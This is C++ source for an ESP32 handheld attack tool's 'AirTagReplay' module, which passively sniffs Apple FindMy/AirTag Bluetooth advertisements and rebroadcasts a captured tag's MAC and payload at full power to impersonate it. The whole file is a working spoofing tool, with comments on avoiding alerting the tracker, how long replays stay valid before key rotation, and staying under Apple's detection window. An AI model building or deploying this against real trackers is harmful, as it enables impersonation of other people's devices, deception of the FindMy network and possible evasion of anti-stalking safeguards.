// ===========================================================================
// HailCat AirTagReplay - split out of bluetooth_attacks.cpp (Stage 3, Part C).
// Body is verbatim, including the namespace wrapper.
#include "bluetooth_attacks.h"
#include "ble/ble_common.h"
#include "shared.h"
#include "touch_buttons.h"
#include "utils.h"
#include "icon.h"
#include "nrf24_config.h"
#include "spi_manager.h"
#include "wp_loot_viewer.h"
#include <BLEDevice.h>
#include <BLEAdvertising.h>
#include <SPI.h>
#include <WiFi.h>
#include <SD.h>
#include "esp_gap_ble_api.h"
#include "esp_bt_main.h"
#include "esp_bt.h"
#include "esp_wifi.h"

// ===========================================================================

// Key rotation:   configurable 15/30/60/120 seconds (default 30s)
// Detection:      2000 keys × 30s = ~16.7 hours per full cycle (below Apple's 8hr window)
// ═══════════════════════════════════════════════════════════════════════════

// FindYou namespace removed — feature was not useful
// (removed ~640 lines of P-224 EC key rotation code + 353KB key table)



// ═══════════════════════════════════════════════════════════════════════════
// AIRTAG REPLAY - FindMy Advertisement Sniff & Replay
// Captures real AirTag/FindMy BLE advertisements (MAC + full 31-byte payload)
// then replays them — ESP32 impersonates the real AirTag identity
// Replay works until real AirTag rotates key: 15min near owner, 24hr separated
// ═══════════════════════════════════════════════════════════════════════════

namespace AirTagReplay {

// ═══════════════════════════════════════════════════════════════════════════
// CONSTANTS
// ═══════════════════════════════════════════════════════════════════════════

#define AR_MAX_TAGS        4
#define AR_MAX_VISIBLE     4
#define AR_LINE_HEIGHT     20
#define AR_SCAN_DURATION   4
#define AR_SKULL_Y         (SCREEN_HEIGHT - 48)
#define AR_SKULL_NUM       8
#define AR_BAR_Y           (SCREEN_HEIGHT - 30)

// ═══════════════════════════════════════════════════════════════════════════
// DATA STRUCTURES — 40 bytes per captured tag
// ═══════════════════════════════════════════════════════════════════════════

struct CapturedTag {
    uint8_t mac[6];        // BLE MAC (= PK[0..5] | 0xC0)
    uint8_t payload[31];   // Full raw advertisement payload
    int8_t  rssi;          // Signal strength at capture
    uint8_t battery;       // 0=full, 1=medium, 2=low, 3=critical
    bool    selected;      // User selected for replay
};

// ═══════════════════════════════════════════════════════════════════════════
// HEAP-ALLOCATED STATE — Only 4 bytes BSS (one pointer)
// All module state lives on heap, allocated in setup(), freed in cleanup()
// This avoids DRAM segment overflow at link time.
// ═══════════════════════════════════════════════════════════════════════════

struct ArState {
    CapturedTag captured[AR_MAX_TAGS];
    int8_t tagCount;
    int8_t currentIndex;
    int8_t listStartIndex;
    int8_t totalScans;
    volatile bool replaying;
    volatile bool replayTaskRunning;
    bool exitRequested;
    bool initialized;
    bool staticDrawn;
    bool lastReplayState;
    volatile uint32_t replayCount;
    volatile uint32_t rateWindowCount;
    volatile uint16_t replayRate;
    TaskHandle_t replayTaskHandle;
    BLEScan* pArScan;
    unsigned long lastDisplayUpdate;
    unsigned long lastIconTap;
};

static ArState* S = nullptr;

// ═══════════════════════════════════════════════════════════════════════════
// HELPERS
// ═══════════════════════════════════════════════════════════════════════════

static void arMacToStr(const uint8_t* mac, char* buf, size_t len) {
    snprintf(buf, len, "%02X:%02X:%02X:%02X:%02X:%02X",
             mac[0], mac[1], mac[2], mac[3], mac[4], mac[5]);
}

static const char* arBatteryStr(uint8_t level) {
    switch (level) {
        case 0: return "FULL";
        case 1: return "MED";
        case 2: return "LOW";
        case 3: return "CRIT";
        default: return "???";
    }
}

static uint16_t arBatteryColor(uint8_t level) {
    switch (level) {
        case 0: return HALEHOUND_GREEN;
        case 1: return HALEHOUND_MAGENTA;
        case 2: return HALEHOUND_HOTPINK;
        case 3: return 0xF800;  // Red
        default: return HALEHOUND_GUNMETAL;
    }
}

static const char* arProximityStr(int rssi) {
    if (rssi > -40) return "< 1m";
    if (rssi > -55) return "1-3m";
    if (rssi > -70) return "3-8m";
    if (rssi > -85) return "8-15m";
    return "> 15m";
}

static void arDrawRssiBar(int x, int y, int rssi) {
    int bars = 0;
    if (rssi > -40) bars = 5;
    else if (rssi > -55) bars = 4;
    else if (rssi > -65) bars = 3;
    else if (rssi > -75) bars = 2;
    else if (rssi > -90) bars = 1;

    for (int i = 0; i < 5; i++) {
        int barH = 3 + i * 2;
        int barY = y + (12 - barH);
        uint16_t color = (i < bars) ? HALEHOUND_HOTPINK : HALEHOUND_GUNMETAL;
        tft.fillRect(x + i * 4, barY, 3, barH, color);
    }
}

// Gradient color from cyan to hot pink (ratio 0.0 -> 1.0) — same as PhantomFlood
static uint16_t arGradientColor(float ratio) {
    if (ratio > 1.0f) ratio = 1.0f;
    if (ratio < 0.0f) ratio = 0.0f;
    uint8_t r = (uint8_t)(ratio * 255);
    uint8_t g = 207 - (uint8_t)(ratio * (207 - 28));
    uint8_t b = 255 - (uint8_t)(ratio * (255 - 82));
    return tft.color565(r, g, b);
}

// Find existing captured tag by MAC, returns index or -1
static int findCaptured(const uint8_t* mac) {
    for (int i = 0; i < S->tagCount; i++) {
        if (memcmp(S->captured[i].mac, mac, 6) == 0) return i;
    }
    return -1;
}

// ═══════════════════════════════════════════════════════════════════════════
// SCAN ENGINE — Passive BLE scan, captures full FindMy OF advertisement
// ═══════════════════════════════════════════════════════════════════════════

static void processScanResults(BLEScanResults results) {
    int count = results.getCount();

    for (int i = 0; i < count; i++) {
        BLEAdvertisedDevice device = results.getDevice(i);

        if (!device.haveManufacturerData()) continue;

        std::string mfgData = device.getManufacturerData();
        if (mfgData.length() < 27) continue;  // Need at least company(2)+type(1)+len(1)+status(1)+pk22=27

        // Check for Apple company ID (0x004C) + FindMy type (0x12) + OF length (0x19)
        uint8_t compLow  = (uint8_t)mfgData[0];
        uint8_t compHigh = (uint8_t)mfgData[1];
        uint8_t type     = (uint8_t)mfgData[2];
        uint8_t len      = (uint8_t)mfgData[3];

        if (compLow != 0x4C || compHigh != 0x00) continue;  // Not Apple
        if (type != 0x12 || len != 0x19) continue;           // Not FindMy OF

        // Get MAC address
        uint8_t mac[6];
        memcpy(mac, *device.getAddress().getNative(), 6);

        // Check if already captured — update RSSI only
        int existing = findCaptured(mac);
        if (existing >= 0) {
            S->captured[existing].rssi = (int8_t)device.getRSSI();
            continue;
        }

        // Full — can't add more
        if (S->tagCount >= AR_MAX_TAGS) continue;

        // Capture this tag
        CapturedTag& tag = S->captured[S->tagCount];
        memcpy(tag.mac, mac, 6);

        // Reconstruct full 31-byte advertisement payload:
        // getManufacturerData() returns bytes AFTER the AD type header
        // We need to prepend [0x1E, 0xFF] to make the full 31-byte advert
        tag.payload[0] = 0x1E;  // AD Length (30 bytes follow)
        tag.payload[1] = 0xFF;  // Manufacturer Specific Data AD type

        // Copy manufacturer data (up to 29 bytes to fill payload[2..30])
        int copyLen = mfgData.length();
        if (copyLen > 29) copyLen = 29;
        memcpy(&tag.payload[2], mfgData.data(), copyLen);

        // Zero-pad if manufacturer data was shorter than 29 bytes
        if (copyLen < 29) {
            memset(&tag.payload[2 + copyLen], 0, 29 - copyLen);
        }

        // Extract battery from status byte (bits 6-7)
        uint8_t statusByte = (mfgData.length() > 4) ? (uint8_t)mfgData[4] : 0;
        tag.battery = (statusByte >> 6) & 0x03;

        tag.rssi = (int8_t)device.getRSSI();
        tag.selected = false;

        S->tagCount++;

        #if CYD_DEBUG
        char macStr[18];
        arMacToStr(mac, macStr, sizeof(macStr));
        Serial.printf("[REPLAY] Captured tag %d: %s RSSI:%d BAT:%d payload[0..5]=%02X%02X%02X%02X%02X%02X\n",
                      S->tagCount, macStr, device.getRSSI(), tag.battery,
                      tag.payload[0], tag.payload[1], tag.payload[2], tag.payload[3],
                      tag.payload[4], tag.payload[5]);
        #endif
    }
}

static void runScan() {
    S->totalScans++;

    BLEScanResults results = S->pArScan->start(AR_SCAN_DURATION, false);
    processScanResults(results);
    S->pArScan->clearResults();
}

// ═══════════════════════════════════════════════════════════════════════════
// REPLAY ENGINE — Raw ESP-IDF broadcast cycle (same as Phantom Flood)
// Uses captured MAC + payload for exact identity cloning
// ═══════════════════════════════════════════════════════════════════════════

static void doReplayBroadcast(CapturedTag& tag) {
    esp_ble_gap_stop_advertising();

    // Set exact captured MAC address
    esp_ble_gap_set_rand_addr(tag.mac);
    esp_ble_gap_config_adv_data_raw(tag.payload, 31);
    delay(1);

    // Adv params — non-connectable, random address, all channels
    // Declared on stack (not static) — avoids BSS for const struct
    const esp_ble_adv_params_t advP = {
        .adv_int_min = 0x20,
        .adv_int_max = 0x20,
        .adv_type = ADV_TYPE_NONCONN_IND,
        .own_addr_type = BLE_ADDR_TYPE_RANDOM,
        .channel_map = ADV_CHNL_ALL,
        .adv_filter_policy = ADV_FILTER_ALLOW_SCAN_ANY_CON_ANY,
    };
    esp_ble_gap_start_advertising((esp_ble_adv_params_t*)&advP);

    // Real AirTags advertise ~every 2s when separated — match that cadence
    delay(2000);
    esp_ble_gap_stop_advertising();

    S->replayCount++;
    S->rateWindowCount++;
}

// ═══════════════════════════════════════════════════════════════════════════
// CORE 0 REPLAY TASK
// ═══════════════════════════════════════════════════════════════════════════

static void replayTxTask(void* param) {
    S->replayTaskRunning = true;
    unsigned long rateStart = millis();

    while (S->replaying) {
        // Find the selected tag
        int targetIdx = -1;
        for (int i = 0; i < S->tagCount; i++) {
            if (S->captured[i].selected) { targetIdx = i; break; }
        }
        if (targetIdx < 0) {
            S->replaying = false;
            break;
        }

        doReplayBroadcast(S->captured[targetIdx]);

        unsigned long now = millis();
        if (now - rateStart >= 1000) {
            S->replayRate = (uint16_t)S->rateWindowCount;
            S->rateWindowCount = 0;
            rateStart = now;
        }

        vTaskDelay(1);
    }

    S->replayTaskRunning = false;
    vTaskDelete(NULL);
}

static void startReplayTask() {
    if (S->replayTaskHandle != NULL) return;
    xTaskCreatePinnedToCore(replayTxTask, "arReplay", 4096, NULL, 1, &S->replayTaskHandle, 0);
}

static void stopReplayTask() {
    S->replaying = false;
    if (S->replayTaskHandle == NULL) return;

    unsigned long start = millis();
    while (S->replayTaskRunning && (millis() - start < 3000)) {
        delay(10);
    }

    if (S->replayTaskRunning) {
        vTaskDelete(S->replayTaskHandle);
    }

    S->replayTaskHandle = NULL;
    S->replayTaskRunning = false;
    esp_ble_gap_stop_advertising();
}

// ═══════════════════════════════════════════════════════════════════════════
// UI DRAWING — Phase 1: SCAN (list view) / Phase 2: REPLAY (broadcasting)
// ═══════════════════════════════════════════════════════════════════════════

static void arDrawIconBar() {
    tft.drawLine(0, ICON_BAR_TOP, SCREEN_WIDTH, ICON_BAR_TOP, HALEHOUND_MAGENTA);
    tft.fillRect(0, ICON_BAR_Y, SCREEN_WIDTH, ICON_BAR_H, HALEHOUND_GUNMETAL);
    // Back
    tft.drawBitmap(10, ICON_BAR_Y, bitmap_icon_go_back, 16, 16, HALEHOUND_MAGENTA);
    // Scan
    tft.drawBitmap(60, ICON_BAR_Y, bitmap_icon_undo, 16, 16, HALEHOUND_MAGENTA);
    // Play/Stop
    tft.drawBitmap(110, ICON_BAR_Y, bitmap_icon_start, 16, 16,
                   S->replaying ? HALEHOUND_HOTPINK : HALEHOUND_MAGENTA);
    tft.drawLine(0, ICON_BAR_BOTTOM, SCREEN_WIDTH, ICON_BAR_BOTTOM, HALEHOUND_HOTPINK);
}

static void arDrawHeader() {
    tft.fillRect(0, 38, SCREEN_WIDTH, 26, TFT_BLACK);
    tft.drawLine(0, 38, SCREEN_WIDTH, 38, HALEHOUND_HOTPINK);

    drawGlitchTitle(58, "SNIFF");

    tft.drawLine(0, 62, SCREEN_WIDTH, 62, HALEHOUND_HOTPINK);
}

static void arDrawStatus(const char* msg, uint16_t color) {
    tft.fillRect(0, 63, SCREEN_WIDTH, 14, TFT_BLACK);
    tft.setTextSize(1);
    tft.setTextColor(color, TFT_BLACK);
    tft.setCursor(5, 66);
    tft.print(msg);
}

// ═══════════════════════════════════════════════════════════════════════════
// PHASE 1: TAG LIST — scrollable list of captured tags
// ═══════════════════════════════════════════════════════════════════════════

static void arDrawTagList() {
    int listY = 78;
    tft.fillRect(0, listY, SCREEN_WIDTH, SCREEN_HEIGHT - listY, HALEHOUND_BLACK);

    // Header info
    tft.setTextSize(1);
    tft.setTextColor(HALEHOUND_VIOLET, TFT_BLACK);
    tft.setCursor(5, listY);
    tft.printf("TAGS: %d", S->tagCount);
    tft.setCursor(80, listY);
    tft.printf("SCANS: %d", S->totalScans);

    if (S->tagCount == 0) {
        tft.setTextColor(HALEHOUND_MAGENTA, TFT_BLACK);
        tft.setCursor(10, listY + 30);
        tft.print("No FindMy trackers found");
        tft.setTextColor(HALEHOUND_GUNMETAL, TFT_BLACK);
        tft.setCursor(10, listY + 48);
        tft.print("Scanning for AirTags...");
        return;
    }

    int y = listY + 14;
    for (int i = 0; i < AR_MAX_VISIBLE && i + S->listStartIndex < S->tagCount; i++) {
        int idx = i + S->listStartIndex;
        CapturedTag& t = S->captured[idx];

        // Highlight selected / current
        if (idx == S->currentIndex) {
            tft.fillRect(0, y - 1, SCREEN_WIDTH, AR_LINE_HEIGHT, HALEHOUND_DARK);
        }

        // Selection marker
        if (t.selected) {
            tft.setTextColor(HALEHOUND_HOTPINK, (idx == S->currentIndex) ? HALEHOUND_DARK : TFT_BLACK);
            tft.setCursor(2, y + 3);
            tft.print(">");
        }

        // RSSI bars
        arDrawRssiBar(10, y + 1, t.rssi);

        // Short MAC (last 3 octets)
        uint16_t textCol = (idx == S->currentIndex) ? HALEHOUND_HOTPINK : HALEHOUND_MAGENTA;
        tft.setTextColor(textCol, (idx == S->currentIndex) ? HALEHOUND_DARK : TFT_BLACK);
        tft.setCursor(33, y + 3);
        char shortMac[12];
        snprintf(shortMac, sizeof(shortMac), "%02X:%02X:%02X",
                 t.mac[3], t.mac[4], t.mac[5]);
        tft.print(shortMac);

        // Battery
        tft.setTextColor(arBatteryColor(t.battery), (idx == S->currentIndex) ? HALEHOUND_DARK : TFT_BLACK);
        tft.setCursor(93, y + 3);
        tft.print(arBatteryStr(t.battery));

        // RSSI value
        tft.setTextColor(HALEHOUND_VIOLET, (idx == S->currentIndex) ? HALEHOUND_DARK : TFT_BLACK);
        tft.setCursor(130, y + 3);
        tft.printf("%ddB", t.rssi);

        // Proximity
        tft.setTextColor(HALEHOUND_BRIGHT, (idx == S->currentIndex) ? HALEHOUND_DARK : TFT_BLACK);
        tft.setCursor(175, y + 3);
        tft.print(arProximityStr(t.rssi));

        y += AR_LINE_HEIGHT;
    }

    // Footer
    tft.setTextColor(HALEHOUND_GUNMETAL, TFT_BLACK);
    tft.setCursor(5, SCREEN_HEIGHT - 12);
    tft.print("UP/DN=Nav SEL=Choose PLAY=TX");
}

// ═══════════════════════════════════════════════════════════════════════════
// PHASE 2: REPLAY VIEW — broadcasting captured tag identity
// ═══════════════════════════════════════════════════════════════════════════

// PROGMEM skull icon table (pointers live in flash, not DRAM)
static const unsigned char* const arSkulls[AR_SKULL_NUM] PROGMEM = {
    bitmap_icon_skull_wifi,
    bitmap_icon_skull_bluetooth,
    bitmap_icon_skull_jammer,
    bitmap_icon_skull_subghz,
    bitmap_icon_skull_ir,
    bitmap_icon_skull_tools,
    bitmap_icon_skull_setting,
    bitmap_icon_skull_about
};

static void arDrawStaticReplayInfo() {
    tft.fillRect(0, 78, SCREEN_WIDTH, AR_SKULL_Y - 80, TFT_BLACK);

    // Find selected tag
    int selIdx = -1;
    for (int i = 0; i < S->tagCount; i++) {
        if (S->captured[i].selected) { selIdx = i; break; }
    }
    if (selIdx < 0) return;

    CapturedTag& t = S->captured[selIdx];
    int y = 80;

    tft.setTextSize(1);

    // Full MAC
    tft.setTextColor(HALEHOUND_MAGENTA, TFT_BLACK);
    tft.setCursor(5, y);
    tft.print("MAC: ");
    tft.setTextColor(HALEHOUND_HOTPINK, TFT_BLACK);
    char macStr[18];
    arMacToStr(t.mac, macStr, sizeof(macStr));
    tft.print(macStr);
    y += 14;

    // Payload preview (first 8 bytes after header)
    tft.setTextColor(HALEHOUND_MAGENTA, TFT_BLACK);
    tft.setCursor(5, y);
    tft.print("PLD: ");
    tft.setTextColor(HALEHOUND_VIOLET, TFT_BLACK);
    char pldbuf[28];
    snprintf(pldbuf, sizeof(pldbuf), "%02X%02X%02X%02X %02X%02X%02X%02X",
             t.payload[2], t.payload[3], t.payload[4], t.payload[5],
             t.payload[6], t.payload[7], t.payload[8], t.payload[9]);
    tft.print(pldbuf);
    y += 14;

    // Capture RSSI + proximity
    tft.setTextColor(HALEHOUND_MAGENTA, TFT_BLACK);
    tft.setCursor(5, y);
    tft.print("CAP: ");
    tft.setTextColor(HALEHOUND_BRIGHT, TFT_BLACK);
    tft.printf("%ddBm (%s)", t.rssi, arProximityStr(t.rssi));
    y += 14;

    // Battery
    tft.setTextColor(HALEHOUND_MAGENTA, TFT_BLACK);
    tft.setCursor(5, y);
    tft.print("BAT: ");
    tft.setTextColor(arBatteryColor(t.battery), TFT_BLACK);
    tft.print(arBatteryStr(t.battery));
    y += 18;

    // Status line
    if (S->replaying) {
        tft.setTextColor(HALEHOUND_HOTPINK, TFT_BLACK);
        tft.setCursor(5, y);
        tft.print("[!] TRANSMITTING        ");
    } else {
        tft.setTextColor(HALEHOUND_GUNMETAL, TFT_BLACK);
        tft.setCursor(5, y);
        tft.print("[*] Tap play to replay  ");
    }

    S->staticDrawn = true;
    S->lastReplayState = S->replaying;
}

static void arDrawDynamicReplay() {
    // Redraw static on first call or state change
    if (!S->staticDrawn || (S->replaying != S->lastReplayState)) {
        arDrawStaticReplayInfo();
    }

    if (!S->replaying) return;

    tft.setTextSize(1);

    // Replay count + rate
    char buf[36];
    snprintf(buf, sizeof(buf), "[+] TX: %-8lu (%d/s)  ", S->replayCount, S->replayRate);
    tft.setTextColor(HALEHOUND_MAGENTA, TFT_BLACK);
    tft.setCursor(5, 148);
    tft.print(buf);
}

static void arDrawSkulls() {
    int skullStartX = 10;
    int skullSpacing = (SCREEN_WIDTH - 20) / AR_SKULL_NUM;
    int frame = (int)(millis() / 120);

    for (int i = 0; i < AR_SKULL_NUM; i++) {
        int x = skullStartX + (i * skullSpacing);
        tft.fillRect(x, AR_SKULL_Y, 16, 16, TFT_BLACK);

        uint16_t color;
        if (S->replaying) {
            int phase = (frame + i) % 8;
            if (phase < 4) {
                color = arGradientColor(phase / 3.0f);
            } else {
                float ratio = (phase - 4) / 3.0f;
                uint8_t r = 255 - (uint8_t)(ratio * 255);
                uint8_t g = 28 + (uint8_t)(ratio * (207 - 28));
                uint8_t b = 82 + (uint8_t)(ratio * (255 - 82));
                color = tft.color565(r, g, b);
            }
        } else {
            color = HALEHOUND_GUNMETAL;
        }

        const unsigned char* icon = (const unsigned char*)pgm_read_ptr(&arSkulls[i]);
        tft.drawBitmap(x, AR_SKULL_Y, icon, 16, 16, color);
    }

    // TX/OFF label
    int labelX = skullStartX + (AR_SKULL_NUM * skullSpacing) + 5;
    tft.fillRect(labelX - 5, AR_SKULL_Y, 50, 16, TFT_BLACK);
    tft.setTextColor(S->replaying ? HALEHOUND_HOTPINK : HALEHOUND_GUNMETAL, TFT_BLACK);
    tft.setTextSize(1);
    tft.setCursor(labelX, AR_SKULL_Y + 4);
    tft.print(S->replaying ? "TX!" : "OFF");
}

static void arDrawCounterBar() {
    tft.fillRect(0, AR_BAR_Y, SCREEN_WIDTH, 25, TFT_BLACK);

    int barX = 10;
    int barY = AR_BAR_Y + 2;
    int barW = SCALE_W(140);
    int barH = 10;

    tft.drawRoundRect(barX - 1, barY - 1, barW + 2, barH + 2, 2, HALEHOUND_MAGENTA);
    tft.fillRoundRect(barX, barY, barW, barH, 1, HALEHOUND_DARK);

    // Fill proportional to rate (max ~1 replay every 2s = 0.5/s, but show at higher scale)
    float fillPct = (S->replayRate > 0) ? (float)S->replayRate / 2.0f : 0.0f;
    if (fillPct > 1.0f) fillPct = 1.0f;
    int fillW = (int)(fillPct * barW);
    if (fillW > 0) {
        for (int px = 0; px < fillW; px++) {
            float ratio = (float)px / (float)barW;
            uint16_t c = arGradientColor(ratio);
            tft.drawFastVLine(barX + px, barY + 1, barH - 2, c);
        }
    }

    tft.setTextSize(1);
    tft.setTextColor(HALEHOUND_BRIGHT, TFT_BLACK);
    char cntBuf[12];
    snprintf(cntBuf, sizeof(cntBuf), "%lu", S->replayCount);
    tft.setCursor(barX + 4, barY + 1);
    tft.print(cntBuf);

    tft.setTextColor(S->replaying ? HALEHOUND_HOTPINK : HALEHOUND_GUNMETAL, TFT_BLACK);
    tft.setCursor(SCALE_X(160), AR_BAR_Y + 3);
    tft.printf("%d rep/s", S->replayRate);

    if (S->replaying) {
        tft.drawBitmap(SCALE_X(220), AR_BAR_Y + 1, bitmap_icon_skull_bluetooth, 16, 16, HALEHOUND_HOTPINK);
    }
}

// ═══════════════════════════════════════════════════════════════════════════
// START / STOP / TOGGLE REPLAY
// ═══════════════════════════════════════════════════════════════════════════

static void startReplay() {
    // Must have a selected tag
    bool hasSelection = false;
    for (int i = 0; i < S->tagCount; i++) {
        if (S->captured[i].selected) { hasSelection = true; break; }
    }
    if (!hasSelection) return;

    // Deinit scan before replay — can't scan and advertise simultaneously
    if (S->pArScan) {
        S->pArScan->stop();
        S->pArScan = nullptr;
    }
    BLEDevice::deinit(false);
    delay(100);

    // Re-init for advertising
    releaseClassicBtMemory();
    BLEDevice::init("HaleHound");
    delay(150);

    esp_ble_tx_power_set(ESP_BLE_PWR_TYPE_DEFAULT, ESP_PWR_LVL_P9);
    esp_ble_tx_power_set(ESP_BLE_PWR_TYPE_ADV, ESP_PWR_LVL_P9);

    S->replaying = true;
    S->replayCount = 0;
    S->replayRate = 0;
    S->rateWindowCount = 0;
    S->staticDrawn = false;

    // Switch to replay view
    tft.fillRect(0, 63, SCREEN_WIDTH, SCREEN_HEIGHT - 63, TFT_BLACK);
    arDrawIconBar();
    arDrawStatus(">> REPLAYING <<", HALEHOUND_HOTPINK);
    arDrawStaticReplayInfo();
    arDrawSkulls();
    arDrawCounterBar();

    startReplayTask();

    #if CYD_DEBUG
    Serial.println("[REPLAY] Started (Core 0)");
    #endif
}

static void stopReplay() {
    stopReplayTask();

    // Re-init for scanning
    BLEDevice::deinit(false);
    delay(100);

    releaseClassicBtMemory();
    BLEDevice::init("");
    delay(150);

    S->pArScan = BLEDevice::getScan();
    if (S->pArScan) {
        S->pArScan->setActiveScan(false);
        S->pArScan->setInterval(100);
        S->pArScan->setWindow(99);
    }

    S->staticDrawn = false;

    // Switch back to list view
    tft.fillRect(0, 63, SCREEN_WIDTH, SCREEN_HEIGHT - 63, TFT_BLACK);
    arDrawIconBar();
    arDrawStatus("SCAN MODE", HALEHOUND_MAGENTA);
    arDrawTagList();

    #if CYD_DEBUG
    Serial.println("[REPLAY] Stopped, back to scan mode");
    #endif
}

static void toggleReplay() {
    if (S->replaying) {
        stopReplay();
    } else {
        startReplay();
    }
}

// ═══════════════════════════════════════════════════════════════════════════
// PUBLIC FUNCTIONS
// ═══════════════════════════════════════════════════════════════════════════

void setup() {
    if (S && S->initialized) return;

    #if CYD_DEBUG
    Serial.println("[REPLAY] Initializing AirTag Sniff+Replay...");
    #endif

    // Heap-allocate all state (zero-init)
    if (!S) {
        S = (ArState*)calloc(1, sizeof(ArState));
        if (!S) {
            Serial.println("[REPLAY] ERROR: calloc failed");
            return;
        }
    } else {
        memset(S, 0, sizeof(ArState));
    }

    tft.fillScreen(HALEHOUND_BLACK);
    drawStatusBar();
    arDrawIconBar();
    arDrawHeader();

    // Tear down WiFi before BLE init
    WiFi.mode(WIFI_OFF);
    delay(50);

    // Init BLE for scanning
    releaseClassicBtMemory();
    BLEDevice::init("");
    delay(150);

    S->pArScan = BLEDevice::getScan();
    if (!S->pArScan) {
        Serial.println("[REPLAY] ERROR: getScan() returned NULL");
        tft.setTextColor(HALEHOUND_HOTPINK, TFT_BLACK);
        tft.setCursor(10, 100);
        tft.print("BLE INIT FAILED");
        S->exitRequested = true;
        return;
    }
    S->pArScan->setActiveScan(false);  // Passive — don't alert the tracker
    S->pArScan->setInterval(100);
    S->pArScan->setWindow(99);

    S->initialized = true;

    // First scan
    arDrawStatus("SCANNING...", HALEHOUND_MAGENTA);
    runScan();
    if (S->tagCount > 0) {
        char sbuf[24];
        snprintf(sbuf, sizeof(sbuf), "%d TAGS FOUND", S->tagCount);
        arDrawStatus(sbuf, HALEHOUND_GREEN);
    } else {
        arDrawStatus("NO TAGS - RESCAN", HALEHOUND_GUNMETAL);
    }
    arDrawTagList();

    S->lastDisplayUpdate = millis();

    // Consume lingering touch from menu selection
    waitForTouchRelease();

    #if CYD_DEBUG
    Serial.printf("[REPLAY] Ready, found %d tags\n", S->tagCount);
    #endif
}

void loop() {
    if (!S || !S->initialized) return;

    touchButtonsUpdate();

    // ── Icon bar touch ──────────────────────────────────────────────────
    if (millis() - S->lastIconTap > 250) {
        uint16_t tx, ty;
        if (getTouchPoint(&tx, &ty)) {
            if (ty >= ICON_BAR_Y && ty <= (ICON_BAR_BOTTOM + 4)) {
                waitForTouchRelease();

                // Back button (x: 10-30)
                if (tx >= 5 && tx <= 30) {
                    if (S->replaying) stopReplay();
                    S->exitRequested = true;
                    S->lastIconTap = millis();
                    return;
                }
                // Scan button (x: 60-80)
                else if (tx >= 50 && tx <= 80) {
                    if (!S->replaying && S->pArScan) {
                        arDrawStatus("SCANNING...", HALEHOUND_MAGENTA);
                        runScan();
                        char sbuf[24];
                        snprintf(sbuf, sizeof(sbuf), "%d TAGS FOUND", S->tagCount);
                        arDrawStatus(sbuf, HALEHOUND_GREEN);
                        arDrawTagList();
                    }
                    S->lastIconTap = millis();
                    return;
                }
                // Play/Stop button (x: 110-130)
                else if (tx >= 100 && tx <= 135) {
                    if (S->tagCount > 0) {
                        // If no tag selected yet, auto-select current
                        if (!S->replaying) {
                            bool anySelected = false;
                            for (int i = 0; i < S->tagCount; i++) {
                                if (S->captured[i].selected) { anySelected = true; break; }
                            }
                            if (!anySelected) {
                                S->captured[S->currentIndex].selected = true;
                            }
                        }
                        toggleReplay();
                    }
                    S->lastIconTap = millis();
                    return;
                }
            }
        }
    }

    // ── Hardware buttons ────────────────────────────────────────────────
    if (buttonPressed(BTN_BACK) || buttonPressed(BTN_BOOT)) {
        if (S->replaying) stopReplay();
        S->exitRequested = true;
        return;
    }

    if (!S->replaying) {
        // ── SCAN PHASE INPUT ────────────────────────────────────────────
        if (buttonPressed(BTN_UP)) {
            if (S->currentIndex > 0) {
                S->currentIndex--;
                if (S->currentIndex < S->listStartIndex) S->listStartIndex--;
                arDrawTagList();
            }
        }

        if (buttonPressed(BTN_DOWN)) {
            if (S->currentIndex < S->tagCount - 1) {
                S->currentIndex++;
                if (S->currentIndex >= S->listStartIndex + AR_MAX_VISIBLE) S->listStartIndex++;
                arDrawTagList();
            }
        }

        if (buttonPressed(BTN_SELECT)) {
            if (S->tagCount > 0) {
                // Deselect all, select current (single selection)
                for (int i = 0; i < S->tagCount; i++) S->captured[i].selected = false;
                S->captured[S->currentIndex].selected = true;
                arDrawTagList();
            }
        }

        if (buttonPressed(BTN_RIGHT)) {
            // Start replay if a tag is selected
            if (S->tagCount > 0) {
                bool anySelected = false;
                for (int i = 0; i < S->tagCount; i++) {
                    if (S->captured[i].selected) { anySelected = true; break; }
                }
                if (!anySelected) {
                    S->captured[S->currentIndex].selected = true;
                }
                startReplay();
            }
        }

        // Touch to select device in list
        int touched = getTouchedMenuItem(92, AR_LINE_HEIGHT, min((int)AR_MAX_VISIBLE, (int)(S->tagCount - S->listStartIndex)));
        if (touched >= 0) {
            int idx = S->listStartIndex + touched;
            // Deselect all, select touched
            for (int i = 0; i < S->tagCount; i++) S->captured[i].selected = false;
            S->captured[idx].selected = true;
            S->currentIndex = idx;
            arDrawTagList();
        }
    } else {
        // ── REPLAY PHASE INPUT ──────────────────────────────────────────
        if (buttonPressed(BTN_SELECT) || buttonPressed(BTN_LEFT)) {
            stopReplay();
        }

        // Dynamic display update at ~10fps
        if (millis() - S->lastDisplayUpdate >= 100) {
            arDrawDynamicReplay();
            arDrawSkulls();
            arDrawCounterBar();
            S->lastDisplayUpdate = millis();
        }
    }

    yield();
}

bool isExitRequested() {
    return S ? S->exitRequested : false;
}

void cleanup() {
    if (S) {
        stopReplayTask();

        if (S->pArScan) {
            S->pArScan->stop();
            S->pArScan = nullptr;
        }

        BLEDevice::deinit(false);

        free(S);
        S = nullptr;
    }

    #if CYD_DEBUG
    Serial.println("[REPLAY] Cleanup complete");
    #endif
}

}  // namespace AirTagReplay
